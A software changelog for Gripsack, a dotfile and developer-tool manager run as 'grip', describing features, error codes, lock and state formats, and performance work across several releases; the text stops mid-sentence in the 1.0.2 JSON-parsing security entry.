# Changelog

User-visible changes per release. Design decisions live in the
[RFC registry](docs/rfcs/README.md); this file is for "what's new for me".


## [Unreleased]

- **`grip release PATH...`** (#925, #949, D-0136), also `grip detach`, stops managing a path and leaves what it shows: a link becomes a plain file, a block loses its markers and keeps its lines, a copy, a seed or some keys stay. The entry leaves `gripsack.toml`, or the file leaves `home/`. What stood there before Gripsack is kept, and `W0512` says where.
- **`grip adopt` takes back an edited block and edited keys** (#931, #949) into their workspace file. `--seed`, `--block` and `--patch KEYS` adopt a path in that mode, as `--copy` does.
- **`{ patch = { theme = "dark" } }` owns some keys of a JSON, TOML or INI file** (#948, D-0135) and leaves the rest to its program: comments, order and spacing stay, and no change to another key is drift. Each key gets back what it had when it goes. `{ patch = "PATH" }` reads the keys from a workspace file. A path moves between `patch` and another mode in two applies (`E0519`).
- **`"seed"` puts a file in place once** (#947, D-0134) and leaves it to its program: no later edit is drift. A file that was there already is never touched. When the entry goes, a file nobody changed goes with it.
- **`{ absent = true }` keeps a path empty** (#947). What stands there needs `--take-over`, and comes back with all its permission bits on a rollback or when the entry goes.
- **`{ copy = "PATH", private = true }`** (#926, #947) deploys a file as `0600`, or `0700` when it is executable, from the first `grip apply`. `{ seed = "PATH", private = true }` does too.
- **A directory switches between one link and a link for each file in one command** (#946, D-0133), and back, with `grip apply` or `grip rollback`. Until now `E0518` asked for a generation in between. `E0518` is now only for what would stay in the way: a file of yours, an edit, or the file that was there first, which `--take-over` keeps in the state directory.
- **Directories Gripsack made are removed when they are empty** (#540, #946) and no longer needed. A directory that was there before, or that you put something in, stays. Those an earlier version made are not known, and stay.
- **No longer managing a file gives back what was there first** (#945, D-0132), also when you edited it and used `--take-over` more than once: until now the last edit came back and the first file did not. The edit `--take-over` replaces is kept, `apply` names the copy and `grip status` lists it.
- **A rollback into a path looks at what stands there now** (#945) and gives that back later, not what stood there the first time.
- **A file you put back by hand at a managed path is an edit** (#945): `grip apply` asks for `--take-over` instead of replacing it again.
- **The state directory is of `format` 3 after the first `grip apply` or `grip rollback`** (#945). A state directory of 1.x is read as it is. Going back to a 1.x `grip` is refused with `E0502`.
- **A `path:` tool is a snapshot** (#944, D-0131). `grip lock` copies the directory into the store, `grip rollback` brings back the bytes that ran then, and an edit makes the lock stale: `grip lock` or `grip apply` takes the directory again, and `--locked` refuses until then. A lock of version 1 with a `path:` tool has to be locked again. A link that leaves the directory is refused (`E0303`).
- **`editable = "DIR"`, or `editable:DIR`** (#944), is the live directory that `path:` was: edits take effect at once and are not rolled back. Write it where you relied on that. `grip env --json`, `grip status` and `grip plan` say which tools are live.
- **Two versions of one tool in one lock** (#943, D-0130): two environments may declare one tool name for two versions or sources, and each declaration has its own pin. Where layers meet, the later one's tool is used. `E0120` is gone.
- **`gripsack.lock` is of version 2** (#943). A lock of version 1 still works as it is, with `--locked` too; `grip check` says so (`W0225`) and `grip lock` rewrites it without moving a pin. A 1.x `grip` refuses the new file with `E0201`: update every machine that shares the lock first.
- **Every pin has a trust grade** (#943): `attested` when the publisher's `ASSET.sha256` agrees, `upstream_digest` when the service that serves the file states its digest, `mirror_tofu` when only the first download does. `grip update --check --json` and `grip status` show them. A checksum file that disagrees refuses the download (`E0301`).
- **A tool of another environment need not run on this machine to be locked** (#516): `E0223` is for the environment in use.
- **An environment can extend one that extends** (#941, D-0128): `extends` takes any graph without a cycle. A layer comes after all it extends, once. Files with one level keep their order. `E0127` now names an environment that extends itself, a name listed twice, or a cycle, with its path.
- **A layer can remove** (#941): `KEY = { remove = true }` in `tools`, `env`, `files`, `hooks` or `mirrors` of an environment takes away what the layers before it gave. In `files` the destination goes with all below it. A later layer can give the key again. A removal of nothing is `E0135`.
- **A variable can extend the caller's** (#942, D-0129): `{ prepend = […], append = […] }` in `[env]` puts members around the value the variable has outside, layer over layer; `{ unset = true }` takes it away. `PATH` may be extended too, behind the environment's commands; only replacing it is `E0123`.
- **One grammar for values** (#942): `[env]` and a hook's `env` take the same strings, lists, `{ tool, path }`, `{ home }`, `{ caller }` and `{ set }`. Every 1.x value keeps its meaning.
- **A link can point under the home directory** (#942): `{ symlink = "~/PATH" }`.
- **The model and its basis** (#939, #940): `docs/spec/model.md` lists every kind of value and every memory with the commands that make, use and delete it, and the `test` gate fails on a gap no open issue covers. `docs/basis/` holds 28 tasks of a week at a workstation and 13 workflows; 1.7.4 does 1 of the 28 and all 13; this version does more, as `docs/basis/tools.toml` says.
- **`E0701` is gone** (#939): every name `grip --help` lists is a command, and none is reserved.
- **Docs** (#935): which command asks whether the lock answers the file, when hooks run, in what order and with which variables, and that a `path:` tool is live and not rolled back.

## [1.6.0] — Authoring comfort

- **`grip adopt PATH [--copy] [-e ENV]`** (#487, RFC `2026-12-09-adopt-into-home`):
  - Copies regular files or directory trees from `$HOME` into `home/` (or `home.ENV/` with `-e ENV`) without ever writing `$HOME` or `$GRIPSACK_HOME` (`ADOPT-5`), respecting `[home] exclude` and `[files] exclude`, preserving executable bits, and validating every file and the augmented `home_plan` before writing a single byte.
  - Backed by Lean-proved Ring 0 `gripsack_kernel::adopt::decide` (`ADOPT-1`–`ADOPT-3`): every `CopyIn` or `Overwrite` composes with `deploy::decide` to yield `Nothing` or `Install` (never `Drift` or `Displace`) on the next `grip apply`.
  - Refuses private files (`0600`/`0700`) without `--copy` (`E0707` suggesting `--copy`, which adds `"~/P" = "copy"` to `[files]`), refuses paths outside `~`, missing paths, symlinks (suggesting `{ symlink = "TARGET" }` for absolute targets), `block` / command / `{ tool }` / external-link destinations (`E0707`), and workspace conflicts (`E0708`).

- **`grip add` and `grip remove`** (#486, #800, RFC `2026-12-09-add-and-remove`):
  - `grip add SPEC… [-e ENV] [--name NAME]` appends short-form declarations to `[tools]` or `[environments.ENV.tools]` (creating missing tables and noting `(new environment)`), preserving comments, ordering, and `=` column alignment without re-serialising `gripsack.toml`, then completes `gripsack.lock` in memory and writes both files only after every check succeeds (`E0702`, `E0703`, `E0706`, `E0220` under `--locked`).
  - Re-running `grip add` for a tool already declared in the same table with the same source performs an in-place re-pin (`#800`) and verifies every `{ tool, path }` reference in `[files]`, `[env]`, and `[hooks]` against the newly locked tree (`E0126` with neither file written on mismatch).
  - `grip remove NAME…` deletes declarations (including `[tools.NAME]` sub-tables, keeping empty table headers) and drops lock blocks, refusing unknown tools with did-you-mean help (`E0704`) and tools still referenced by `[files]`, `[env]`, `[hooks]` (`env`, `inputs`, or `#!/usr/bin/env NAME`), or launchers (`E0705`).

- **Opt-in stable project tool links (`tool_paths = true`)** (#687, RFC `2026-12-07-project-tool-paths`):
  - Projects may set top-level `tool_paths = true` (refused in the home workspace with `E0134`) so `sync`, `run`, and `shell` atomically maintain `.gripsack/tools/NAME` (default) and `.gripsack/environments/ENV/tools/NAME` (named environments) for every tool in the environment including `bin = []` library tools.
  - Backed by Lean-proved Ring 0 `gripsack_kernel::view::decide` (`VIEW-1`): equal identity performs zero writes, unowned/foreign `.gripsack` paths are refused (`E0501`) untouched, switching pins the union of old and new closures in `roots/projects/HASH` before renaming `$GRIPSACK_HOME/views/HASH`, and old-only pins are narrowed only after the pointer is synced.
  - Opt-out manifests keep identical 1.0 `EnvDigest`s and incur zero workspace writes; `gc` cleans up stale `$GRIPSACK_HOME/views/HASH` pointers when a project root is forgotten without touching project files.

- **Typed tool paths and colon-joined lists in `[env]`** (#539, RFC `2026-12-09-env-tool-paths`, D-0033):
  - `[env]` and `[environments.NAME.env]` now accept `{ tool = "NAME" [, path = "GLOB"] }` and non-empty colon-joined lists `[...]` of strings and tool references (in both projects and home; `PATH` remains refused with `E0123`; unknown or environment-unreachable tools are `E0121`; non-unique globs and resolved `:` in list members are `E0126`).
  - Under `grip run`, `grip shell`, and `grip env`, tool paths resolve to concrete store/prefix/workspace paths covered by the environment's process lease (including `bin = []` tools), leaving 1.0 `EnvDigest`s unchanged when unused.
  - In home sessions (`generations/N/session/env.{sh,fish}`), tool-path variables resolve through `$GRIPSACK_HOME/current/tools/NAME` (backed by `generations/N/tools/NAME`), so already-sourced shells follow `apply` and `rollback`.

- **Copy out of a tool tree (`{ tool = "NAME", as = "copy" }`)** (#711, RFC `2026-12-09-tool-copy`):
  - `[files]` tool entries now accept `as = "copy"` (or explicit `as = "link"`; other values including `as = "block"` are refused with `E0103`) and optional `exclude = [GLOB…]` on `as = "copy"` (`E0102` on `as = "link"`).
  - Expands single files or directory trees from a tool's store/path tree into ordinary managed copy slots so sibling consumer files (such as fontconfig `.uuid` files) survive `apply`, tool updates, and `rollback` (compatible with 1.0.x `status`/`rollback` at `format = 1`).
  - `plan --json` reports `mode: "copy"`, `kind` (`file`/`executable`/`symlink`), `tool: "NAME"`, and `source` relative to the tool's tree.

- **Shared `[files] exclude` list** (#713, RFC `2026-12-09-shared-exclude`):
  - `[files] exclude = [GLOB…]` applies to every workspace-directory `[files]` tree (`link`, `copy`, and `{ link = "dir/", whole = true }`, across `[files]` and `[environments.NAME.files]`), unioned with each entry's own `exclude`, while leaving `[home] exclude` (for `home/` and `home.NAME/`), single-file entries, blocks, and `{ tool }` entries unchanged.
  - `[environments.NAME.files] exclude` is refused with `E0102` pointing to `[files] exclude`.

- **Did-you-mean suggestions and project `home.NAME/` warning** (#488):
  - Unknown keys (`E0102`), unknown source schemes (`E0104`), unknown tool references (`E0121`), and unknown environment names (`E0122`, `E0402`) now suggest the unique nearest valid spelling in their help line when within edit distance (restricted Damerau-Levenshtein; ties are never guessed).
  - `grip check` in a project workspace now also emits `W0130` for `home.NAME/` layer directories alongside `home/`.

## [1.5.0] — Launchers, whole-directory links, and shell activation

- **Shell activation (`grip env`, `grip hook`, `activate_in`, live-view GC) & direnv** (#326, #796, #797, #688):
  - `grip env [-e ENV] [--shell sh|fish] [--json]` is strictly read-only (`FsRead` + `Host`, `ENV-7`): emits POSIX or fish exports when `envs/DIGEST` is already prepared (or a one-line stderr note otherwise), and with `--json` reports `environment`, `id` (`GRIPSACK_ENV_ID`), `prepared`, `root`, and `commands` (`name`, `tool`, `path`) without fetching, writing, or creating a root.
  - `grip hook bash|zsh|fish` sources `$GRIPSACK_HOME/current/session/env.{sh,fish}`, appends `~/.local/bin` to `PATH` only if absent (`ENV-9`), activates prepared project or home `activate_in` directories on `cd`, restores prior `PATH` and variables (including empty and unset variables) exactly on leaving, and stays O(1) with zero forks per repeated prompt.
  - Added `[environments.NAME] activate_in = ["~/dir"]` (longest prefix wins; project overrides `activate_in`; duplicate directory refused with `E0129`; `W0130` in projects; 1.0.x refuses with `E0102`).
  - `grip gc` and `doctor --repair` scan `/proc/*/environ` via `FsRead` to preserve any superseded `envs/DIGEST` and its store objects while a live process has that view on `PATH` (modeled in `models/Launch.tla` with mutant `Launch-gc-ignores-env-root.cfg`).
  - Documented the three-line direnv `use_gripsack()` library function over `grip env` in `docs/spec/env.md`.

- **Managed environment identity (`GRIPSACK_ENV_ID`)** (#797, D-0117):
  - `grip run` and `grip shell` set `GRIPSACK_ENV_ID` to `1-` followed by the first 16 lower-case hexadecimal digits of the prepared environment's `EnvDigest` (including `path:` tool directories), computed before setting `GRIPSACK_ENV_ID`, so build directories (`cmake -B build/$GRIPSACK_ENV_ID`) and editors track managed environment changes without depending on store layout.

- **Project prompt name (`name = "..."`)** (#690):
  - Optional top-level `name` in a project's `gripsack.toml` overrides the project directory's name in `GRIPSACK_SHELL` (`NAME` for default, `NAME:ENV` for named environments) and affects nothing else; refused in the home workspace with `E0134` and by 1.0.x readers with `E0102`.

- **Declared-only run (`grip run --declared`)** (#798, RFC `2026-12-18-run-declared`):
  - `grip run --declared [-e ENV] -- COMMAND [ARGS…]` accepts only a bare command name declared by the resolved environment (direct export, alias, or launcher, after layer folding) and executes the exact prepared entry under `envs/DIGEST/bin/COMMAND` without falling back to the caller's `PATH`.
  - Any undeclared command or path containing `/` is refused with `E0406` from the manifest and lock alone before fetching, preparing, or starting anything; default `grip run` behavior is unchanged.

- **Whole-directory links (`{ link = "dir/", whole = true }`)** (#612, #736–#739, RFC `2026-12-05-whole-directory-links`, D-0116):
  - Deploy a workspace real directory as one read-only symlink to a shared store tree (`mode: "whole"`, kernel mode `Link`, `plan --json` `mode: "link", kind: "tree", source: "dir", tool: null`), keeping sibling files, empty directories, executable bits, and safe internal relative symlinks together across updates and rollbacks even when the checkout is absent (`exclude` applied before hashing; absolute, escaping, dangling, or cyclic symlinks refused with `E0303`).
  - Added Lean-proved Ring 0 `deploy::whole_overlap` (`DEP-52`) enforcing symmetric cross-generation overlap refusal (`E0518`) on `plan`, `apply`, and `rollback` before `current` switches, alongside Ring 0 `overlay` intra-generation overlap refusal (`E0129`) and explicit `--take-over` directory archiving (`capture::step`).
  - Atomically upgrades `$GRIPSACK_HOME/format` to `2` before writing any generation with a `mode: "whole"` slot (while leaving workspaces without `whole = true` at `format = 1`), guaranteeing `grip 1.0.x`–`1.4.x` refuse upfront with `E0502` and leave `$HOME` and state byte-identical.

- **Command launchers (`bin` fixed argument vectors)** (#611, #744–#747, RFC `2026-12-05-command-launchers`):
  - A tool's `bin` array now accepts `{ COMMAND = { run = [PROGRAM, ARG, …] } }` where `PROGRAM` is `{ path = REL [, tool = NAME] }` and each `ARG` is a literal string, `{ path = REL [, tool = NAME] [, prefix = STRING] }`, or `{ home = REL [, prefix = STRING] }` (joined to the invoking process's absolute `HOME` at launch).
  - Canonical recipes are recorded in optional `[tool.linux-x86_64.launch]` with explicit `tool`, omitted empty `prefix`, and an optional framed `spec` digest section (leaving unmodified tools' digests and lock bytes unchanged).
  - Materialized as deterministic, read-only derived one-command executable trees (`store/DIGEST/COMMAND`) via a pure `/bin/sh` single-quoted `exec` renderer with confined in-tree program/path verification (`E0214`), shared across `grip run`/`shell`, home command links, and `#!/usr/bin/env COMMAND` hooks, with full GC pinning of derived trees and referenced tool trees/Conda prefixes across rollback, and `plan --json` reporting `mode: "link", kind: "launcher", source: ""`.

## [1.4.0] — Ring 0 calculi core, generalized hook inputs, and runtime performance

- **Unified Ring 0 calculi & Tauten 2.0.3 verification** (Milestone 1.2, #825, #826, #840–#843, #853, #856):
  - Consolidated layer/path/command/part resolution into Lean-proved `gripsack-kernel::overlay` (`OVR-1`–`OVR-6`), barrier-checked filesystem mutation plans into `gripsack-kernel::fs_plan` (`FSP-1`–`FSP-3`), host admission & workspace discovery into `env_admit`/`discover`, and live-root-aware repair classification into `repair`.
  - Upgraded to Tauten 2.0.3 with compiler-backed MIR/HIR purity locks (`tauten.v2.toml`, zero baseline debt), `#[tauten::startup]`, `#[tauten::must_finish]` on `Sealed`, `#[tauten::persisted]` locks, and single-session in-Lean `Tauten.Calibrate` (`75 claims / 0 failures`).

- **Runtime performance, batched barriers, O(N log N) Ring 0 calculi, and jemalloc on musl** (#859, #864, #865, #860, #863, #811, #678, RFC `2026-12-28-runtime-performance`):
  - **Fast warm commands & zero wasted I/O** (#864): warm `grip run` / `sync` skip unnecessary `getconf` / mirror / manifest work (~1.4 ms median); direct ELF `DT_VERDEF` glibc probe; `pread` + buffered `FsReader`; byte-scanner lock splitting; single-parse `apply`/`status`; ephemeral process-root fsync removal with opportunistic reaping; persistent `$GRIPSACK_HOME/cache/conda-repodata` (`0700`); `OnceLock` sealed `PinnedHelper` caching.
  - **Batched barriers & parallel archive/prefix pipelines** (#860): Lean-proved `publish_beside_batch_plan` and `sweep_retire_batch_plan` in `gripsack-kernel::fs_plan`, 8-worker parallel `Fs::sync_dirs`, tee-hashed downloads, single-pass `tar::admit`, in-flight `TreeRecorder`, dir-FD caching across archive unpacking and Conda prefix linking (`$GRIPSACK_HOME/cache/package-trees`), and parallel multi-tool `prefetch` / multi-part `lock` downloads.
  - **Lean-proved O(N log N) Ring 0 calculi & persistent Conda session** (#863): binary-search `retention::unreferenced`, linear grouped `overlay::resolve_overlay_sorted` (`OVR-6`), two-pointer `deploy::worklist_sorted` and `converge::turns_sorted`, batched dir-FD-cached `store/object/prefix.rs`, and persistent `gripsack-conda --session` reusing Tokio, TLS pools, and Rattler's in-memory `Gateway` across requests. No-op `grip apply` on 2,230 destinations drops from ~12 s (#716) to ~70 ms.
  - **Static musl allocator (`tikv-jemallocator`)** (#811): adopted `tikv-jemallocator` on `cfg(target_env = "musl")` in `grip` and `gripsack-conda` after benchmarking musl `mallocng`, `mimalloc`, and `jemalloc` (3.4%–13.1% faster across all commands, zero regressions, lower short-command RSS, and byte-identical reproducible builds).
  - **Faster local CI & proof iteration** (#865): incremental Lake cache for `local_ci.py proofs` (419 s cold → 30 s warm), per-file SHA-256 `touch-changed` in `Dockerfile`, and parallel TLC in `scripts/check_models.sh`.

- **Generalized hook inputs, DAG scheduling, and per-input `grip plan` reasons** (#795, #812–#815, RFC `2026-12-27-generalized-hook-inputs`):
  - Replaced legacy `watch` on hooks (`E0102`) with `inputs = […]` covering all five closed namespaces: deployed overlay destinations (`"~/…"`, `"/…"`), workspace globs (`"rel/…"`), manifest `[env]` variables (`{ env = "NAME" }`), resolved tools and subtrees (`{ tool = "NAME" [, path = "GLOB"] }`, hashing live `path:` tool contents and independent of custom `bin` directories), and predecessor hooks (`{ hook = "NAME" }`).
  - Added `{ dest = "~/…" | "/…" }` in `hook.env`, statically checked against resolved `kernel::overlay` destinations (`E0132`).
  - Added Ring 0 Lean-proved path globbing (`glob::{path, can_enter_below, requires_literal_dir}`, `HOOK-4`) and hook input selection/canonicalization/diffing/topological scheduling/disposition (`kernel::inputs`, `HOOK-3`, `HOOK-5`–`HOOK-8`). Cycles across `{ hook }` dependencies are refused with `E0133`; failed predecessors block transitive dependents (exit 3, receipt untouched) while independent hooks still run.
  - Replaced multi-layer `v1` hook hashing and `deploy/watch.rs` with single-pass workspace observation (`deploy/inputs.rs`), host-path-independent `gripsack-hook-v2` Merkle digests, and `format: 2` per-atom hook receipts in `hooks/NAME` and `generations/N/manifest` (seamlessly upgrading legacy 64-hex receipts). `grip plan` (text and `--json` `hook_reasons`) now states which inputs made each hook due without ever exposing variable values.

## [1.1.6] — Plan and apply agree

- **An edited `copy` no longer makes every `apply` run every hook** (#805, D-0113): a new Lean-proved kernel decision (`deploy::settle`, `DEP-48`) separates real repairs (where at least one destination writes) from drift-only observations. On an unchanged manifest whose only differences are drift, `grip apply` reports the drift (`E0501`) and runs only hooks that are already due, without writing `pending`, converging, forgetting hook receipts, or printing `Applied generation N again`.
- **`grip plan` lists every hook a repair will run** (#789): `plan` (text and `--json`) calls the same `deploy::settle` decision as `apply`, so a missing deployed file on an unchanged generation lists every hook that repair will re-execute without mutating the home or hook receipts. `plan --check` continues to exit 1 when any destination is drifted.
- **Pinned proof-record tooling** (#808, D-0112): `cargo-tauten` 0.10.1 is now pinned as both writer and checker of `proofs/claims.json`, enforced in `scripts/local_ci.py proofs`.
- **Kernel cooldown tests** (#753): added full truth-table unit tests for `cooldown::replace`.

No changes to manifests, lock files or stored generations: 1.1.5 and 1.1.6 read each other's state. Upgrade with `grip self-update`.

## [1.1.5] — Says what it does

- **`E0701` reserved commands no longer name a future release** (#806): `grip add`, `remove`, `adopt`, `env` and `hook` now answer that the command is reserved and not in this release, with what to do meanwhile.
- **`systemctl --user` works in hooks** (#818): hooks now inherit `XDG_RUNTIME_DIR` and `DBUS_SESSION_BUS_ADDRESS` when set (overridden by `[env]` and the hook's own `env`, never saved and outside the hook digest), so the documented systemd user-timer recipe works under `grip apply`, `rollback` and recovery.
- **`apply`, `rollback` and recovery say what they put back** (#817): each destination restored during convergence prints `Put back PATH (file)` or `Put back PATH (link to TARGET)` before `Applied generation N` / `Rolled back to generation N`, reading link targets from the kept object without resolving them.
- **`gc` and `gc --dry-run` distinguish logical bytes from estimated reclaimable space** (#791): summaries now report logical entry bytes separately from an inode- and link-count-aware allocation estimate (`estimated reclaimable …`, or `unknown` when allocation metadata is unavailable), instead of calling logical totals `Would free`.
- **`status` prints one line per taken-over directory** (#660): directories displaced by `apply --take-over` fold into `destination → visible copy (taken over, generation N)` under `Kept by gripsack:` instead of appearing twice and saying `it came out unexpectedly`; the private archive path and caveat move behind `status --verbose` (and remain in `doctor`).

No changes to manifests, lock files or stored generations: 1.1.4 and 1.1.5 read each other's state. Upgrade with `grip self-update`.

## [1.1.4] — Lower memory use for large home files

`grip plan` and the home preview in `grip status` now hash regular link
and copy sources in chunks instead of keeping all their bytes. On a settled
128 MiB copy, `plan --check` used 7 MiB of peak memory instead of 263 MiB
and took 124 ms instead of 308 ms. With sixteen 8 MiB links it used 7 MiB
instead of 135 MiB. These are medians of seven interleaved runs against
1.1.3 on WSL2/ext4 with native release builds (#676).

`grip apply` still captures the bytes it installs. It streams comparisons
with existing files and avoids hashing the same captured bytes twice during
admission. It still independently verifies each newly staged tree (#469).

No changes to manifests, lock files or stored generations. Upgrade with
`grip self-update`.

## [1.1.3] — Faster status and generation checks

`grip status` and `grip status PATH` read the active generation instead of
checking whether every saved generation can be rolled back to. A broken
store link in an older generation no longer prevents an ownership lookup.
`grip generations` and `grip doctor` still check each named file, but walk
to the store once for consecutive linked home files (#785, #469).

On a home with 2,000 linked files and five generations, `status PATH`
went from 455 ms to 16 ms, `status` from 522 ms to 80 ms, `generations`
from 433 ms to 89 ms, and `doctor` from 485 ms to 139 ms. These are
medians of nine interleaved runs of native release builds against 1.1.2
on WSL2/ext4, with other builds running. The ownership lookup made 100
`openat` calls instead of 100,113.

No changes to manifests, lock files or stored generations. Upgrade with
`grip self-update`.

## [1.1.2] — Faster plans and unchanged applies

`grip plan` and `grip apply` now walk to a source directory once for
consecutive files in it, rather than starting at `/` for every file (#675).
`grip plan --json` also matches destinations to their sources in one pass
instead of searching the plan for each destination (#469).

On a settled home with 2,000 linked files in 20 directories, `plan --check`
went from 91 ms to 30 ms, `plan --json` from 102 ms to 33 ms, and an
unchanged `--locked apply` from 98 ms to 35 ms. With the workspace eight
directories deeper, that apply went from 139 ms to 34 ms. These are
medians of 11 interleaved runs of native release builds on WSL2/ext4
against 1.1.1, with no hooks.

No changes to manifests, locks or stored generations. Upgrade with
`grip self-update`.

## [1.1.1] — Faster first applies and Conda locks

Upgrade from 1.1.0 or 1.0.x. Nothing to change in your files: every
manifest, lock and state is read as it is, and 1.1.0 and 1.0.4 read the
state 1.1.1 writes (the old-reader tests check it). Measured on WSL2 ext4.

**A first apply of 2,000 linked home files takes about half as long**
(19.3 s on 1.1.0, 9.6 s now). An apply used to wait on four disk barriers
per new file and two more for a recovery receipt; now a new file in the
store is sealed before it is named and the store is synced once per apply
(#649), each generation directory is synced once (#646), and the temporary
names a switch plans are recorded once in its `pending` record instead of
one receipt each (#777). Crash safety is unchanged and checked the same way:
a TLA+ model and power-loss tests at every cut. One recovery outcome moves:
a first apply cut between writing `pending` and switching `current` now
finishes on the next command instead of stopping with `E0509`.

**Editing one home file no longer copies the others again.** An apply looks
an object up in the store before staging it, so changing one of 2,000 files
takes 0.94 s instead of 5.80 s (#650).

**A Conda lock spends a third of the time unpacking.** Sealing a tree into
the store now takes its files' disk barriers eight at a time. A fresh lock
of `conda:python@3.13` (22 packages, about 11,000 files) went from 22.2 s to
7.1 s (#770). The same applies to every GitHub and URL tree.

**Also:** `grip lock` reads the later pages of a long GitHub release list
concurrently (#657); hashing a large file reads it a bounded chunk at a
time (#676); a crash during a home apply could leave a store name pointing
at an empty tree that the next sweep removed (#769, found by the crash
explorer, not seen in the field).

## [1.1.0] — Building on the 1.0 foundation

Upgrade from 1.0.4. Every file, lock and state written by 1.0.x is read as it
is, and a file that uses none of the new keys locks to the same bytes. A file
that uses a new key needs Gripsack 1.1: 1.0.4 refuses it and changes nothing,
which the old-reader tests check for each addition.

**A `[files]` link to a path Gripsack does not manage.** Porters kept
`ln -sfn /opt/vendor/bin/clangd ~/.local/bin/clangd` in a hook, outside
generations. Now:

```toml
[files]
"~/.local/bin/clangd" = { symlink = "/opt/vendor/bin/clangd" }
```

The link is deployed, taken over and rolled back like any destination; its
target is never read, so it may be missing. `plan --json` shows it as
`kind: "external-link"` with its `target`. `grip doctor` warns (`W0517`, exit
0) when the target of a current link is not there; `E0516` refuses a target
that is the link itself or inside the state directory. A file that uses the
key needs Gripsack 1.1, and the state it writes is read by 1.0.x as an
ordinary link (#613).

**A hook can watch the workspace files it reads.** A hook ran again only when
its script, variables or tools changed, so a hook that merges
`inputs/settings.json` into an application's own settings went stale when you
edited the JSON. Name its inputs:

```toml
[hooks]
merge-settings = { run = "scripts/merge", watch = ["inputs/settings.json", "inputs/fragments/**"] }
```

The bytes of the matched files are part of the hook's digest: editing,
adding, renaming or removing one makes the hook due, and `grip plan --check`
says so. A touch, a mode change or an unrelated file does not. Globs are
relative to the workspace root, and `.git` is never searched. A watched link is
refused (`E0509`). A file with `watch` needs Gripsack 1.1 to read it (#608).

**Commands in another directory.** An environment can link its commands
somewhere other than `~/.local/bin`, for a machine whose non-interactive
`PATH` does not have it:

```toml
[environments.remote]
bin = "/usr/local/bin"
```

`[home] bin` sets it for every environment. The commands move there instead
of `~/.local/bin`, nothing else in that directory is touched, and a program
of yours at a command's path is refused until `--take-over`. Switching
environments moves the links, and a rollback moves them back. Hooks find the
commands of their own generation first on `PATH`. A file that uses the key
needs Gripsack 1.1; a generation it writes is read, kept and rolled back to by
1.0.x (#610).

**An environment can state the glibc of its machines.** With an old VM and a
new laptop, `[defaults] glibc = "2.28"` held every laptop-only tool to 2.28,
and each had to repeat `glibc = "2.39"` in table form. Now:

```toml
[environments.laptop]
glibc = "2.39"
```

A tool is held to its own `glibc`, else the least of the environments that
contain it, so `grip check` still catches a tool the old machine would run.
Lowering an environment's `glibc` makes `check` name exactly the tools it
holds, and the help names `[environments.NAME]`. Without the key nothing
changes: the lock and every spec digest are 1.0's. A file that uses it needs
Gripsack 1.1 (#632).

**One `url:` tool made of several downloads.** `url` also takes a table
from a path in the tool's tree to an `https` URL: a bare file is stored at
its path, an archive is unpacked and stripped under it. Eight font weights
or seven Typst packages become one tool and one `[files]` line. Each part
is pinned with its own `sha256` in a `[[tool.linux-x86_64.part]]` table,
verified before it is unpacked, and the assembled tree is the tool's
`tree`. Paths that are equal, nested or equal with case ignored are
refused (`E0129`); commands are not inferred, only `bin` names them.
`grip update NAME` prints one `PATH: OLD → NEW` line per part whose bytes
moved. A string `url` is unchanged in every byte (#633).

### Fixes

**A first copy onto a Windows drive works from WSL.** On a `drvfs` mount
(`/mnt/c/...`), `apply` no longer fails with `E0509: Invalid argument` when a
copy, link or block goes where nothing stands yet: drvfs has no
`RENAME_NOREPLACE`, so Gripsack creates the destination with an exclusive
hard link or symlink instead, which still never replaces a file that appears
there meanwhile. Removing a managed file from such a mount still needs that
rename and fails as before (#589).

**Glibc is found without `ldd`.** On a system that has `getconf` but no
`ldd`, glibc checks work again. If neither probe gives a version, `E0401`
now says the version could not be determined, and what to restore, instead
of claiming glibc is absent (#598).

**The first locked apply from a fresh dotfiles clone just works.**
`grip apply --locked --yes` in a new clone registers it as the home
workspace; no separate `grip init --home` and no `E0404` (#588).

**Assets named `64-bit` are read as x86_64.** A release such as vale's
`vale_3.30.0_Linux_64-bit.tar.gz` is now chosen without `asset = "…"` (#631).

## [1.0.4] — Fixes from real deployments

Upgrade from 1.0.3. No format changes: the file, lock and state written by
1.0.x are read as they are. Fixes from the porter's second round of field
feedback (#707) and from porting C++ projects to per-project environments.

**`grip doctor --repair` repairs a corrupt deployed tree.** As root, a tool can
write through a `[files]` link into the read-only store (fontconfig's
`fc-cache` did). `doctor --repair` now re-fetches or re-admits such a tree and
replaces it without breaking its links or changing the generation; if it can't
verify the replacement bytes, it leaves the tree in place. `apply` warns when it
runs as root (#708).

**Adopting or taking over a copy never leaves it writable by others.** The
execute bit comes from the source; a group-writable `0664` stays as your umask
made it. `plan` reports the observed and wanted modes instead of guessing that
the filesystem keeps no permission bits (#710).

**Hooks find tools on your `PATH`.** A hook searches the environment's commands
and the system directories first, then the caller's `PATH`, so a vendor `git`
in `/opt/…/bin` works (#712).

**A failed hook exits 3, not 2.** `apply` and `rollback` exit 3 when the new
generation stands but a hook failed; a refused apply still exits 2 (#714).

**`grip update` says when a project's build directories need reconfiguring.**
It names each project environment whose toolchain changed: a CMake build
directory configured against it keeps the old compiler's store path, which
`grip gc` may remove. Configure it again (`cmake -B build --fresh`) or use a
new build directory (#689).

**`W0308` no longer repeats on every lock.** A package with activation scripts
is named when you declared it, or when a dependency's scripts are new or can't
be compared; a settled lock stays quiet (#691).

- Apply and rollback exit 3 when the generation stands but a hook failed. A refused apply still exits 2 (#714).
- Hooks can find vendor tools on the caller's `PATH`. Deployed commands and system directories still take precedence (#712).

## [1.0.3] — Faster cold locks, plans, GC and launches

Upgrade from 1.0.2. No format changes: the file, lock and state written by
1.0.x are read as they are, and lock bytes are unchanged.

**Cold locks fetch concurrently.** `grip lock` and `grip update` look up up to
four GitHub releases at once, sharing each host's rate-limit cooldown (#635),
and download, verify and unpack up to four independent assets at once (#656).
A cold locked apply fills the store for up to four tools at once (#637). Lock
bytes, diagnostics and the first reported error still follow tool order. On a
proxied fixture of eight tools a cold lock went from 965 to 302 ms.

**Large homes plan faster.** `grip check` and `grip plan` group home files by
destination before choosing layer winners instead of rescanning every claim
(proved equivalent in Lean): `check` on 20,000 files went from 745 to 64 ms
(#668). Planning a linked home file hashes its contents once instead of twice
(#670).

**`grip gc` no longer retries every staging name from zero** for each object
it removes: 256 removed trees take 256 renames instead of 32,896 (#669).

**Launches read the workspace once.** `run`, `shell` and `sync` resolve the
environment from the manifest and lock that completing the lock already read
(#672).

**Unpacking a tar reads each payload once** while materializing its links,
halving the bytes read from the spool (#671).

## [1.0.2] — Security update for JSON parsing

Upgrade from 1.0.1. No format changes: the file, lock and state written by
1.0.0 and 1.0.1 are read as they are.

**Security: `serde_json` 1.0.157.** `grip` and its Conda helper parse JSON
